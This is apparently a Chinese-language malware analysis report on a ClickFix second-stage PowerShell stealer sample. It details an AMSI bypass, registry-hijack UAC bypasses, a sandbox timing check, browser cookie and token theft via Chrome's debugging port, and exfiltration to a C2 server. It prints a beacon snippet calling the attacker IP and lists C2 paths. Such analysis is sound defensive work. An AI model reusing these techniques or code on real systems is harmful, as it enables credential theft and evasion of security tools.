# [sample] UnknownFamily_123.ps1_be998574（ClickFix 二阶段明文 PowerShell 窃密载入器 `123.ps1`：WinHTTP COM 规避、多路径 UAC 静默提权与本地浏览器 DevTools 凭据收割剖析）

* **攻击类型**：其他用户行为诱骗（ClickFix 链路二阶段 PowerShell 投递与凭据窃密载荷） · 通过 WinHTTP COM 信标、反射字段扫描绕过、多路径 UAC 提权及 Chromium ABE / CDP 调试端口提取浏览器 Cookie、密码、Microsoft Token Broker 令牌与 Wi-Fi 凭据
* **活跃时间与地区**：2026-08-01 05:56:27 首次捕获（MalwareBazaar 平台入库） · 未限定单一国家/地区（面向 Windows 桌面端 Chromium/Firefox 系浏览器及 Microsoft 365 用户） · 样本文件大小 `55,877` 字节（`969` 行明文 PowerShell 脚本）；原始单样本档案未披露具体感染规模与涉案金额
* **涉事软件与样本**：
  * **样本文件名与平台**：`123.ps1`（Windows 明文 PowerShell 二阶段载荷，与 ClickFix 行为检测标签 `Behavior:Win32/ClickFix.SZZ` 相关联）
  * **恶意家族与标签**：`UnknownFamily`（MalwareBazaar 标签：`ps1`）
  * **C2 与下载端点（已去活）**：主控信标与数据回传基址 `hxxps://213[.]145[.]86[.]112`；上线/阶段打点路径 `/t/pixel.gif?r=&m=...`、数据回传接口 `/t/event`、远端内存工具载荷 `/cdn/chunks/polyfill-7e2b.min.js`（`Invoke-PowerChrome`）及提权后下载路径 `/cdn/chunks/vendor-9f3a1c.min.js`；本地浏览器调试查询端点 `http://127.0.0.1:<Port>/json` 与 `/json/new`（默认端口 `19876`、`19877`、`19878`）
  * **SHA-256**：`be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UnknownFamily_be99857449d2_be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UnknownFamily_be99857449d2856d.ps1`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：二阶段落盘启动与 WinHTTP COM / 扫描绕过初始化

* **行为序列与强迫交互**：
  1. 本脚本作为 ClickFix 社工投递链或同类执行诱骗的二阶段载荷启动后，首先将 `$_burl='hxxps://213[.]145[.]86[.]112'` 设为最高优先级信标，并立即调用 `WinHttp.WinHttpRequest.5.1` COM 组件向 `/t/pixel.gif?r=&m=stage2_entry` 发起 GET 请求，向攻击者回传阶段二成功进入信号。
  2. 为规避 Windows Defender 对 `powershell.exe` 同时使用 Web 请求 cmdlet（`Invoke-WebRequest` / `WebClient`）和 `ScriptBlock::Create` 触发 `Behavior:Win32/ClickFix.SZZ` 行为告警，脚本刻意删除内置别名 `alias:irm`，重定义 `irm` 函数为 `WinHttp.WinHttpRequest.5.1` 原生 Win32 COM 封装。
  3. 随后通过 `[PSObject].Assembly` 反射定位 `System.Management.Automation.AmsiUtils` 并置位 `amsiInitFailed` 为 `$true`，再从 `/cdn/chunks/polyfill-7e2b.min.js` 拉取 Base64 编码的辅助工具集（`Invoke-PowerChrome`）并通过 `[ScriptBlock]::Create(...)` 在内存中直接加载执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段前端诱骗话术（该脚本为后端二阶段明文 PowerShell 载入器，直接依赖前置阶段诱导执行）。

#### 阶段 2：宿主环境判断、多路径静默 UAC 提权与 RunAs 回退

* **行为序列与强迫交互**：
  1. 脚本检测当前进程是否具有管理员权限（`$_isAdmin`）以及用户是否属于本地管理员组 `S-1-5-32-544`（`$_isLocalAdmin`）。若未提权，则构造离盘的 `-EncodedCommand` 提权重启桩代码（同时在代码注释中记录针对 `uac_m1_sc` / `uac_m2_wsr` / `uac_m3_fod` 及过往 `$env:TEMP\upd.ps1` 落盘清理的演进逻辑）。
  2. 针对 `ConfigurationRemotingServer`（WinGet DSC 宿主环境）或分离令牌本地管理员（`$_isLocalAdmin`），脚本依次尝试三类无弹窗静默 UAC 绕过通道，以及辅助工具链提供的 `Invoke-AbortHydrationEscalate`：
     - 劫持 `HKCU:\Environment\windir` 环境变量并触发计划任务 `\Microsoft\Windows\DiskCleanup\SilentCleanup`（以 `HighestAvailable` 权限运行，执行后等待 `2000ms` 并删除注册表项以逃避 EDR 长时间驻留告警）；
     - 劫持 `HKCU:\Software\Classes\AppX3xxs313wwkfjhythsb8q46xdsvu8p2v\Shell\open\command` 并隐蔽拉起 `wsreset.exe`；
     - 劫持 `HKCU:\Software\Classes\Folder\shell\open\command` 并执行 `sdclt.exe /KickOffElev`。
  3. **真实用户交互回退**：若当前用户为非本地管理员的标准用户（无法通过静默 UAC 旁路提权），脚本直接调用 `Start-Process powershell -Verb RunAs -ArgumentList "-NonI -W H -EncodedCommand ..."` 弹出系统 UAC 提权确认框，诱导用户点击“是”完成权限提升。
* **真实诱骗原话 / 界面文案**：原文未披露自定义窗口诱骗话术（非管理员分支直接依赖 Windows 系统原生 `RunAs` UAC 提权确认对话框）。

#### 阶段 3：反沙箱时间检测与特征库锁定

* **行为序列与强迫交互**：
  1. 进入主收集流程后，脚本通过 `[Environment]::TickCount` 与 `[Threading.Thread]::Sleep(2500)` 校验时间差；若实际耗时低于 `1800ms`（判定处于加速跳过的虚拟机/沙箱仿真环境），则立即静默退出。
  2. 在真实主机上，脚本尝试调用加载的 `Invoke-SigLock` 阻断 Defender 在采集期间更新安全特征库，为后续敏感读取创造时间窗口。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：多维浏览器凭据解密、本地 CDP 调试端口接管与系统令牌收割

* **行为序列与强迫交互**：
  1. **Chromium 系浏览器主密钥解密与锁死文件复制**：遍历 Chrome、Edge、Brave、Opera、OperaGX 与 Vivaldi 用户目录。针对 Chrome v20 应用绑定加密（ABE，`APPB` 头），若当前非 SYSTEM 身份则借由 `Invoke-Impersonate-System` 模拟 SYSTEM 进程令牌解开外层 DPAPI，再还原身份解内层 DPAPI，并调用 CNG `NCrypt` 与 `AES-GCM`（含特定掩码异或回退）还原主密钥；针对被浏览器独占锁定的 `Network\Cookies` 与 `Login Data` 数据库，先尝试 `FileShare.ReadWrite` 读取，失败后通过 `Win32_ShadowCopy` 创建 VSS 卷影副本（12 秒超时，按盘符缓存复用并在结束后统一销毁）完成拷贝。
  2. **本地 Chrome DevTools Protocol（CDP）平行绕过**：为彻底绕开 ABE 密钥解密限制，脚本在端口 `19876`（Chrome）、`19877`（Edge）、`19878`（Brave）检测或利用计划任务 `TASK_LOGON_INTERACTIVE_TOKEN`（避免提权态启动 Chrome 触发自动降权而丢失 `--remote-debugging-port` 参数）以隐藏窗口拉起目标浏览器并附加 `--remote-debugging-port`；随后请求 `http://127.0.0.1:<Port>/json` 及 `/json/new` 创建页面上下文，建立 WebSocket 连接发送 `Network.getAllCookies` 一次性导出全部明文 Cookie，最后 `taskkill /F /T` 清理调试进程并按 `--restore-last-session` 恢复用户原有浏览器窗口以防察觉。
  3. **Firefox 系浏览器、M365 SSO 令牌与 Wi-Fi 密钥采集**：遍历 Firefox、Waterfox、LibreWolf、Floorp 与 Zen 的 `cookies.sqlite`；读取 `%LOCALAPPDATA%\Microsoft\TokenBroker\Cache\*.tbres` 收集 Microsoft 365 / Azure AD SSO 刷新令牌；调用 `netsh wlan show profile name=... key=clear` 提取本机保存的明文 Wi-Fi 密码。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（全程静默或后台恢复窗口执行，刻意隐藏对用户的感知干扰）。

#### 阶段 5：Gzip 压缩外传与内存反取证清理

* **行为序列与强迫交互**：
  1. 脚本采集主机名、用户名、系统版本及上述全部凭据与 Cookie 数据后，先转换为压缩 JSON，再经 `GZipStream` 压缩与 Base64 编码封装为 `{"gz":"..."}` 信封（控制请求体在反向代理 `50 MB` 限制以内），通过 `WinHttp.WinHttpRequest.5.1` 强制向 HTTPS 接口 `/t/event` 发起 `POST` 回传。
  2. 回传完成后置空 `$result` 变量、调用 `[System.GC]::Collect()` 强制垃圾回收释放敏感字节，并尝试删除临时提权脚本 `$env:TEMP\upd.ps1` 完成反取证清痕。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **明文可读结构与 C2 / 行为规避注释**：
  * 全脚本为 `55,877` 字节未加壳明文 PowerShell（起始标识 `$_burl='https://...'`），内含详尽工程注释，明确解释各对抗模块针对的检测点（如 `Behavior:Win32/ClickFix.SZZ`、`Behavior:Win32/UACBypassExp.T!g`、MDE 对 `HKCU:\Environment\windir` 的云端标记以及 `%TEMP%` 落盘拦截）。
* **WinHTTP COM 替换 `irm` 与扫描缓冲区绕过锚点**：
```powershell
$_burl='https://213[.]145[.]86[.]112'
try{$_b0=New-Object -ComObject WinHttp.WinHttpRequest.5.1;$_b0.SetTimeouts(0,5000,5000,5000);$_b0.Open('GET',"$_burl/t/pixel.gif?r=&m=stage2_entry",$false);$_b0.Option(4)=13056;$_b0.Send()}catch{}
Remove-Item alias:irm -Force -EA 0
function irm([string]$Uri){ ... New-Object -ComObject WinHttp.WinHttpRequest.5.1 ... }
```
* **本地 DevTools 端点探测与字符数组字符串混淆特征**：
  * 脚本对关键调试关键字采用变量拆分（`$_c1='--remote-debugging-port'`、`$_c2='Network.getAllCookies'`、`$_c3='webSocketDebuggerUrl'`、`$_c4='/json'`），并在无现成调试页签时通过 `WinHttp.WinHttpRequest.5.1` 请求 `http://127.0.0.1:$Port/json/new` 触发空白页生成以便读取完整会话 Cookie。
* **反取证内存与临时文件清理锚点**：
```powershell
$result = $null
[System.GC]::Collect()
try { if (Test-Path ($env:TEMP + '\upd.ps1')) { Remove-Item ($env:TEMP + '\upd.ps1') -Force -EA 0 } } catch {}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [https://bazaar.abuse.ch/sample/be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c/](https://bazaar.abuse.ch/sample/be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c/)
* **真实下载样本**：
  * **来源**：MalwareBazaar（标签：`ps1`；首次捕获：`2026-08-01 05:56:27`）
  * **SHA-256**：`be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/UnknownFamily_be99857449d2_be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/UnknownFamily_be99857449d2856d.ps1`
  * **关联本地历史归档路径**：`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\be99857449d2856d\be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c.ps1`；`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\be99857449d2856d\be99857449d2856dd5a84e21c8a3d5e0e01456adb44062ddec5a6b4970d8d42c.zip`（归档解压密码 `infected`）
